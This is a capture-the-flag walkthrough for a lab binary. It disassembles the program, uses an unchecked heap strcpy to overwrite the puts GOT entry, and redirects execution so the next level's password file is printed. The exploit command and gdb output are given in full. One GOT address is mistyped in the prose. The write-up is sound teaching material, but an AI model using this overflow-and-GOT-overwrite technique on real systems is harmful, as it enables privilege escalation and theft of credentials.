# Level 7


<br>

### >> [Flag file](./flag) <<

<br>

### >> [Source file](./source.c) <<

<br>


## TL;DR:

```bash
./level7 $(printf 'AAAAAAAAAAAAAAAAAAAA\x28\x99\x04\x08') $(printf '\xf4\x84\x04\x08') | head -n 1
```

<br>


## Explanation:


#### Step 1:

- What's in the home directory:
```bash
ls -la
```

> ```
> total 17
> dr-xr-x---+ 1 level7 level7   80 Mar  9  2016 .
> dr-x--x--x  1 root   root    340 Sep 23  2015 ..
> -rw-r--r--  1 level7 level7  220 Apr  3  2012 .bash_logout
> -rw-r--r--  1 level7 level7 3530 Sep 23  2015 .bashrc
> -rwsr-s---+ 1 level8 users  5648 Mar  9  2016 level7
> -rw-r--r--+ 1 level7 level7   65 Sep 23  2015 .pass
> -rw-r--r--  1 level7 level7  675 Apr  3  2012 .profile
> ```


#### Step 2:

- Let's see what functions are in the `level7` binary:
```bash
gdb -q ./level7
info function
```

> ```
> 0x0804836c  _init
> 0x080483b0  printf
> 0x080483b0  printf@plt
> 0x080483c0  fgets
> 0x080483c0  fgets@plt
> 0x080483d0  time
> 0x080483d0  time@plt
> 0x080483e0  strcpy
> 0x080483e0  strcpy@plt
> 0x080483f0  malloc
> 0x080483f0  malloc@plt
> 0x08048400  puts
> 0x08048400  puts@plt
> 0x08048410  __gmon_start__
> 0x08048410  __gmon_start__@plt
> 0x08048420  __libc_start_main
> 0x08048420  __libc_start_main@plt
> 0x08048430  fopen
> 0x08048430  fopen@plt
> 0x08048440  _start
> 0x08048470  __do_global_dtors_aux
> 0x080484d0  frame_dummy
> 0x080484f4  m
> 0x08048521  main
> 0x08048610  __libc_csu_init
> 0x08048680  __libc_csu_fini
> 0x08048682  __i686.get_pc_thunk.bx
> 0x08048690  __do_global_ctors_aux
> 0x080486bc  _fini
> ```
> `main` and `m` are the interesting functions here.


#### Step 3:

- Let's disassemble those functions:

```bash
set pagination off
disas m
disas main
```

> ```asm
> Dump of assembler code for function m:
>    0x080484f4 <+0>:   push   %ebp
>    0x080484f5 <+1>:   mov    %esp,%ebp
>    0x080484f7 <+3>:   sub    $0x18,%esp                ; allocate 24 bytes on stack
>    0x080484fa <+6>:   movl   $0x0,(%esp)               ; arg1 = NULL
>    0x08048501 <+13>:  call   0x80483d0 <time@plt>      ; time(NULL) -> returns timestamp
>    0x08048506 <+18>:  mov    $0x80486e0,%edx           ; %edx = 0x80486e0 (== "%s - %d\n")
>    0x0804850b <+23>:  mov    %eax,0x8(%esp)            ; arg3: %eax (time(NULL))
>    0x0804850f <+27>:  movl   $0x8049960,0x4(%esp)      ; arg2: 0x8049960 (symbol <c>)
>    0x08048517 <+35>:  mov    %edx,(%esp)               ; arg1: %edx ("%s - %d\n")
>    0x0804851a <+38>:  call   0x80483b0 <printf@plt>    ; printf("%s - %d\n", c, time(NULL))
>    0x0804851f <+43>:  leave
>    0x08048520 <+44>:  ret
> End of assembler dump.
> ```
> It reads the content of the global var `c` and prints it with the current timestamp.

> ```asm
> Dump of assembler code for function main:
>     0x08048521 <+0>:    push   %ebp
>     0x08048522 <+1>:    mov    %esp,%ebp
>     0x08048524 <+3>:    and    $0xfffffff0,%esp
>     0x08048527 <+6>:    sub    $0x20,%esp                ; allocate 32 bytes on stack for locals/args
>     0x0804852a <+9>:    movl   $0x8,(%esp)               ; arg1 = 8
>     0x08048531 <+16>:   call   0x80483f0 <malloc@plt>    ; malloc(8) -> first struct pointer
>     0x08048536 <+21>:   mov    %eax,0x1c(%esp)           ; [esp+0x1c] = struct1
>     0x0804853a <+25>:   mov    0x1c(%esp),%eax
>     0x0804853e <+29>:   movl   $0x1,(%eax)               ; struct1->id = 1
>     0x08048544 <+35>:   movl   $0x8,(%esp)               ; arg1 = 8
>     0x0804854b <+42>:   call   0x80483f0 <malloc@plt>    ; malloc(8) -> buffer for struct1
>     0x08048550 <+47>:   mov    %eax,%edx
>     0x08048552 <+49>:   mov    0x1c(%esp),%eax
>     0x08048556 <+53>:   mov    %edx,0x4(%eax)            ; struct1->buf = buf1 (offset +4)
>     0x08048559 <+56>:   movl   $0x8,(%esp)               ; arg1 = 8
>     0x08048560 <+63>:   call   0x80483f0 <malloc@plt>    ; malloc(8) -> second struct pointer
>     0x08048565 <+68>:   mov    %eax,0x18(%esp)           ; [esp+0x18] = struct2
>     0x08048569 <+72>:   mov    0x18(%esp),%eax
>     0x0804856d <+76>:   movl   $0x2,(%eax)               ; struct2->id = 2
>     0x08048573 <+82>:   movl   $0x8,(%esp)               ; arg1 = 8
>     0x0804857a <+89>:   call   0x80483f0 <malloc@plt>    ; malloc(8) -> buffer for struct2
>     0x0804857f <+94>:   mov    %eax,%edx
>     0x08048581 <+96>:   mov    0x18(%esp),%eax
>     0x08048585 <+100>:  mov    %edx,0x4(%eax)            ; struct2->buf = buf2 (offset +4)
>     0x08048588 <+103>:  mov    0xc(%ebp),%eax            ; %eax = argv
>     0x0804858b <+106>:  add    $0x4,%eax                 ; %eax += 4    (%eax = &argv[1])
>     0x0804858e <+109>:  mov    (%eax),%eax               ; %eax = *%eax (%eax = argv[1])
>     0x08048590 <+111>:  mov    %eax,%edx                 ; arg2 = %eax  (arg2 = argv[1])
>     0x08048592 <+113>:  mov    0x1c(%esp),%eax
>     0x08048596 <+117>:  mov    0x4(%eax),%eax            ; arg1 = struct1->buf
>     0x08048599 <+120>:  mov    %edx,0x4(%esp)
>     0x0804859d <+124>:  mov    %eax,(%esp)
>     0x080485a0 <+127>:  call   0x80483e0 <strcpy@plt>    ; strcpy(struct1->buf, argv[1])
>     0x080485a5 <+132>:  mov    0xc(%ebp),%eax            ; %eax = argv
>     0x080485a8 <+135>:  add    $0x8,%eax                 ; %eax += 8    (%eax = &argv[2])
>     0x080485ab <+138>:  mov    (%eax),%eax               ; %eax = *%eax (%eax = argv[2])
>     0x080485ad <+140>:  mov    %eax,%edx                 ; arg2 = %eax  (arg2 = argv[2])
>     0x080485af <+142>:  mov    0x18(%esp),%eax
>     0x080485b3 <+146>:  mov    0x4(%eax),%eax            ; arg1 = struct2->buf
>     0x080485b6 <+149>:  mov    %edx,0x4(%esp)
>     0x080485ba <+153>:  mov    %eax,(%esp)
>     0x080485bd <+156>:  call   0x80483e0 <strcpy@plt>    ; strcpy(struct2->buf, argv[2])
>     0x080485c2 <+161>:  mov    $0x80486e9,%edx           ; arg2 = "r" (0x80486e9)
>     0x080485c7 <+166>:  mov    $0x80486eb,%eax           ; arg1 = "/home/user/level8/.pass" (0x80486eb)
>     0x080485cc <+171>:  mov    %edx,0x4(%esp)
>     0x080485d0 <+175>:  mov    %eax,(%esp)
>     0x080485d3 <+178>:  call   0x8048430 <fopen@plt>     ; fopen("/home/user/level8/.pass", "r")
>     0x080485d8 <+183>:  mov    %eax,0x8(%esp)            ; arg3 = FILE* stream
>     0x080485dc <+187>:  movl   $0x44,0x4(%esp)           ; arg2 = 0x44 (68 bytes)
>     0x080485e4 <+195>:  movl   $0x8049960,(%esp)         ; arg1 = 0x8049960 (symbol <c>)
>     0x080485eb <+202>:  call   0x80483c0 <fgets@plt>     ; fgets(c, 0x44, stream)
>     0x080485f0 <+207>:  movl   $0x8048703,(%esp)         ; arg1 = "~~" (0x8048703)
>     0x080485f7 <+214>:  call   0x8048400 <puts@plt>      ; puts("~~")
>     0x080485fc <+219>:  mov    $0x0,%eax                 ; return 0
>     0x08048601 <+224>:  leave
>     0x08048602 <+225>:  ret
> End of assembler dump.
> ```
> It does some things with malloc and strcpy, but the interesting part is that it reads the content of the file `/home/user/level8/.pass` into the global var `c` and then prints `~~`.

> The goal is to edit the GOT to call the `m` function instead of `puts` when the program prints `~~`. This way, we can print the content of the file `/home/user/level8/.pass` and get the flag.


#### Step 4:

- The malloc of `struct1->buf` is only 8 bytes long and `strcpy` is not protected.

- Let's then get the offset to overflow the buffer and overwrite the GOT entry of `puts` with the address of `m` function:
```bash
./level7 Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1Ab2Ab3Ab4Ab5Ab6Ab7Ab8Ab9Ac0Ac1Ac2Ac3Ac4Ac5Ac6Ac7Ac8Ac9Ad0Ad1Ad2Ad3Ad4Ad5Ad6Ad7Ad8Ad9Ae0Ae1Ae2Ae3Ae4Ae5Ae6Ae7Ae8Ae9Af0Af1Af2Af3Af4Af5Af6Af7Af8Af9Ag0Ag1Ag2Ag3Ag4Ag5Ag bla
```

> We get an offset of **20**.


#### Step 5:

- We're gonna replace by the `puts` GOT entry:
```bash
gdb -q ./level7
disas 0x08048400
```

> Dump of assembler code for function puts@plt:
>    0x08048400 <+0>:     jmp    *0x8049928
>    0x08048406 <+6>:     push   $0x28
>    0x0804840b <+11>:    jmp    0x80483a0
> End of assembler dump.
> The GOT entry is `0x804928` so the 1st argument will be:
> ```bash
> printf 'AAAAAAAAAAAAAAAAAAAA\x28\x99\x04\x08'
> ```

- The second argument should be the address of `m` function:
```bash
printf '\xf4\x84\x04\x08'
```

- All together, we get:
```bash
./level7 $(printf 'AAAAAAAAAAAAAAAAAAAA\x28\x99\x04\x08') $(printf '\xf4\x84\x04\x08')
```


<br>

[[<<]](/level6/walkthrough.md) &nbsp; [[Back to main page]](/Readme.md) &nbsp; [[>>]](/level8/walkthrough.md)
